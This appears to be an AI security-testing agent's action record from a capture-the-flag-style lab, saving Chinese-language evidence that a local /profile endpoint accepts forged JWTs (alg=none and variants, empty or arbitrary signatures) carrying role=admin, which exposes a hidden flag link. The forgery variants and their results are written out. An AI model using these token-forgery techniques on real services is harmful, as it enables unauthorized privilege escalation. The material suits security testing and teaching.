# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"JWT 签名校验缺失矩阵（全部 GET /profile，payload 均为 {\"username\":\"user\",\"role\":\"admin\"}）：\n1) alg=none、签名为空 -\u003e 200，body \u003ch1\u003eADMIN\u003c/h1\u003e\u003ca style=\"display:none\" href=\"/gettheflag\"\u003eGet the Flag\u003c/a\u003e（73 字节）\n2) alg=None（Base64 首字母大写 JOb25l）-\u003e 200 同 body\n3) alg=NONE（全大写 JOT05F）-\u003e 200 同 body\n4) alg=HS256、签名为空 -\u003e 200 同 body\n5) alg=HS256、签名段为任意字符串 \"unsigned\" -\u003e 200 同 body\n6) alg=none、签名段为任意字符串 \"unsigned\" -\u003e 200 同 body\n基线对照（此前）：role=user 原始 token -\u003e 200 body \u003ch1\u003eUSER\u003c/h1\u003e；无 Cookie -\u003e 302 /login；无法解析的截断 token -\u003e 401 {\"message\":\"Invalid token\"}；role=user token 访问 /gettheflag -\u003e 403 {\"message\":\"Unauthorized\"}。\n\n控制含义：服务器对 alg 取值（none/None/NONE/HS256）与签名段内容（空/任意字符串）完全不校验，仅 Base64URL 解码 payload 并信任 role，垂直提权 user-\u003eadmin 稳定可复现。","evidence_id":"tampered_token_accepted","identifier":"save_alg_variant_matrix","state_delta":"{\"nodes\": [{\"id\": \"vuln:jwt-signature-not-verified\", \"type\": \"vulnerability\", \"attributes\": {\"type\": \"JWT signature not verified\", \"endpoint\": \"http://127.0.0.1:5003/profile\", \"variants_accepted\": \"alg=none/None/NONE/HS256 with empty or arbitrary signature\", \"observed\": \"HTTP 200 with \u003ch1\u003eADMIN\u003c/h1\u003e\", \"impact\": \"vertical privilege escalation user-\u003eadmin\", \"status\": \"confirmed\"}}], \"edges\": [{\"from\": \"http://127.0.0.1:5003\", \"type\": \"has_vulnerability\", \"to\": \"vuln:jwt-signature-not-verified\"}]}","tool_call_id":"call_00_09fqc8w3jds5lbsv1a2gu3ep","tool_name":"do_http_request"}
```

